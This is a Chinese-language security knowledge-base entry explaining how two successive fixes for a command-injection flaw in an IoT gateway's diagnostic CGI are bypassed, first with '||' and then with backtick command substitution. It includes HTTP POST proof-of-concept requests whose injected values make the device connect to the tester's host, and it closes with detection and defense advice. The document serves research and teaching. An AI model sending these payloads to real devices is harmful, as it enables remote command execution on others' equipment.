---
id: iot-gateway-diag-cmd-injection-fix-bypass-separator-backtick-cmdsub
title: 网关 diag 命令注入修复两度绕过：只按 ";" 切分参数（strtok_r）时改用 "||"；Web 过滤 & | ; \ 时改用反引号 / $() 命令替换
type: scenario
domain: iot
path: iot
technique: gateway-diag-cmd-injection-blacklist-bypass-or-backtick-cmdsub
tags:
- iot
- gateway
- command-injection
- filter-bypass
- blacklist
- shell-metacharacter
- backtick
- command-substitution
- strtok
- rce
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1443
  verified_at: '2026-12-20T22:29:25+08:00'
  notes: 已对照原文与图片11/12/14核对：第一轮 strtok_r 只按分号切分→改用 || 绕过（web_tracer_exe.cgi，Tracert_host_text=aa||telnet+192.168.1.56+80||，图12）；第二轮网页 JS isValidUrlName 只滤 & | ; \ →反引号/命令替换绕过（Ping_host_text=`wget+192.168.1.56`，图14），$() 为原文文字提及；PoC 字段与原始包一致；客户端 JS 校验可抓包跳过。
url: /docs/iot/iot-gateway-diag-cmd-injection-fix-bypass-separator-backtick-cmdsub/
draft: false
kb_aliases:
- strtok_r 分号绕过
- '|| 替换分号 命令注入'
- 命令分隔符黑名单绕过
- 反引号绕过命令注入过滤
- $() 命令替换绕过
- 过滤 & | ; \ 绕过
- isValidUrlName 绕过
- web_tracer_exe.cgi || 注入
---

## 一句话结论

网关 diag 命令注入的修复若只做「符号黑名单」，很容易被同类 shell 语法绕过：第一轮在接收参数处用 `strtok_r(param, ";", &save_ptr)` 按 `;` 切分，以为堵住分号就安全——改用 `||`（或 `&&`、换行）即可继续串联命令（`Tracert_host_text=aa||telnet 192.168.1.56 80||`）；第二轮改在网页 JS 里过滤 `& | ; \` 四字符（`isValidUrlName`），仍漏掉命令替换——用反引号 `` `cmd` `` 或 `$()`（都不含被禁字符）即可执行任意命令（`Ping_host_text=`wget 192.168.1.56`` 让设备回连，`nc -lvp 80` 收到 `GET / HTTP/1.1`）。

## 原理

- **被修的点**：[[iot-gateway-boa-web-ping-exe-cgi-diag-ping-command-injection]] —— `/boafrm/web_ping_exe.cgi` 的 `Ping_host_text` 等拼进 `/usr/bin/diag ping …` 后 `execv("/bin/sh","-c")`，diag 脚本 `Ping()` 未加引号导致 `;` 注入。
- **第一轮修复（strtok_r 只按 `;` 切分）**：反汇编 `loc_BD79C`：`strtok_r(s, ";", &save_ptr)`，按 `;` 取段/校验，意图消灭分号注入。
  - 缺陷：Linux shell 的命令连接语法远不止 `;`——`||`（前命令失败则执行后命令）、`&&`（前命令成功则执行后命令）、`|`、换行都能串联命令。原文用 `||` 绕过：`aa||telnet 192.168.1.56 80||`，`aa` 不存在使 `||` 右侧被执行，尾部 `||` 使整条命令语法完整；`nc -lvp 80` 收到设备（192.168.1.1）的回连。
- **第二轮修复（网页 JS 过滤 & | ; \）**：厂商转到网页源码加校验回调：`inValidIPAddr(Address)` 用 `^[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}$` 并校验每段 0–255、首段 ≤223（IP 正则写得很死，无法绕过）；`isValidUrlName(url)` 对非 IP 的输入拒绝 `\`、`&`、`|`、`;` 四个字符，以及长度 <3、精确等于 www/com/org/net/edu/www./.com/.org/.net/.edu 的串。先判 IP 再判域名，两函数合起来仍漏掉 shell 命令替换。
  - 缺陷：POSIX shell 的反引号 `` `cmd` `` 与 `$(cmd)` 是命令替换语法，字符集里没有 `& | ; \`，可直接插进被拼的命令行（如伪造的 host 参数）中被展开执行。原文用 `Ping_host_text=`wget 192.168.1.56`` 绕过，`nc -lvp 80` 收到 `GET / HTTP/1.1`、`Host: 192.168.1.56`、`User-Agent: Wget`。
- **位置缺陷**：第二轮校验写在网页源码（客户端 JS）里，抓包直接改参数即可跳过，真正的过滤必须在服务端。

## 触发条件

- 存在把参数拼进 shell 命令的注入点（如该网关 `/boafrm/web_ping_exe.cgi`、`web_tracer_exe.cgi`）。
- 修复只做「删/切某个分隔符（如 `;`）」或「只拦少数几个字符（如 `& | ; \`）」的黑名单。
- 目标 shell 为 POSIX sh/bash/busybox ash（支持 `||`、`&&`、反引号、`$()`）。
- 用 `||` 时前段命令需失败（如 `aa` 之类不存在的命令）；反引号/`$()` 所在参数在命令行展开即执行。

## 利用步骤

第一轮（strtok_r 只按 `;` 切分）：
1. 反汇编确认参数在拼接前被 `strtok_r(x, ";", &save_ptr)` 按 `;` 处理。
2. 把 payload 的 `;` 换成 `||`，并让前段必然失败：`Tracert_host_text=aa||telnet 192.168.1.56 80||`，POST `/boafrm/web_tracer_exe.cgi`。
3. `nc -lvp 80` 收到来自 192.168.1.1 的连接，绕过成立。

第二轮（网页 JS 只滤 `& | ; \`）：
4. 查看网页源码的 `inValidIPAddr()` / `isValidUrlName()`：IP 正则不可绕；非 IP 走域名分支，仅拒 `\ & | ;`。
5. 用反引号或 `$()` 写 payload：`Ping_host_text=`wget 192.168.1.56``（POST `/boafrm/web_ping_exe.cgi`），`nc -lvp 80` 收到 `GET / HTTP/1.1`。
6. 换成 `` `telnet 192.168.1.56 4444` `` 或 `$(...)` 等即可继续 RCE/反弹 shell。

## PoC

```http
# Round 1：strtok_r 只按 ";" 切分 -> 用 || 绕过（web_tracer_exe.cgi）
POST /boafrm/web_tracer_exe.cgi HTTP/1.1
Host: 192.168.1.1
Content-Type: application/x-www-form-urlencoded

mode_name=web_tracert_exe&nonedata=<随机数>&mode=save&Tracert_interface_select=none&Tracert_ip_version_select=ipv4&Tracert_host_text=aa||telnet+192.168.1.56+80||&Tracert_repetition_Number_text=5&default_flag=1
→ nc -lvp 80 收到来自设备（192.168.1.1）的连接

# Round 2：网页 JS 只过滤 & | ; \ -> 用反引号命令替换绕过（web_ping_exe.cgi）
POST /boafrm/web_ping_exe.cgi HTTP/1.1
Host: 192.168.1.1
Content-Type: application/x-www-form-urlencoded

mode_name=web_ping_exe&nonedata=<随机数>&mode=save&Ping_interface_select=none&Ping_ip_version_select=ipv4&Ping_host_text=`wget+192.168.1.56`&Ping_repetition_Number_text=2&default_flag=1
→ nc -lvp 80 收到 GET / HTTP/1.1 / Host: 192.168.1.56 / User-Agent: Wget
```

## 变体与关联

- 前置漏洞：[[iot-gateway-boa-web-ping-exe-cgi-diag-ping-command-injection]]；同一设备另一处修复事故：[[iot-gateway-restricted-page-query-param-hardcoded-backdoor-account]]。
- 同类「黑名单不全」绕过：[[web-generic-command-injection-semicolon-filter-msfvenom-reverse-shell]]（分号过滤时换无分号载荷）、[[web-generic-command-injection-longtask-name-blacklist-ifs-decimal-ip-wget-pipe]]、[[web-generic-command-injection-amp-decimal-ip-wget-reverse-shell]]、[[web-php-rce-ifs-space-bypass-command-injection]]。
- 变体：`||` 可换 `&&`（前段为真，如 `pwd&&…`）或换行符；反引号可换 `$()`；也可用 `${IFS}`、变量展开等拆分玩法。
- 边界：若改成白名单（只允许合法 IP/域名/数字字符）并在服务端生效，这些绕过失效——原文 IP 正则即无法绕过，走的是域名分支与替换语法。

## 检测与防御

- 检测：诊断接口参数出现 `||`、`&&`、反引号、`$(`、`$`、换行、空格等；host 字段不符合合法 IP/域名格式；设备向异常端口/IP 发起出站连接。
- 防御：服务端白名单校验（严格 IP/域名语法，只允许 `[0-9a-fA-F:.]` 或合法域名字符）；shell 侧变量加引号或改用参数数组；黑名单只能当纵深防御、不能作为唯一防线；校验不能放在前端 JS。
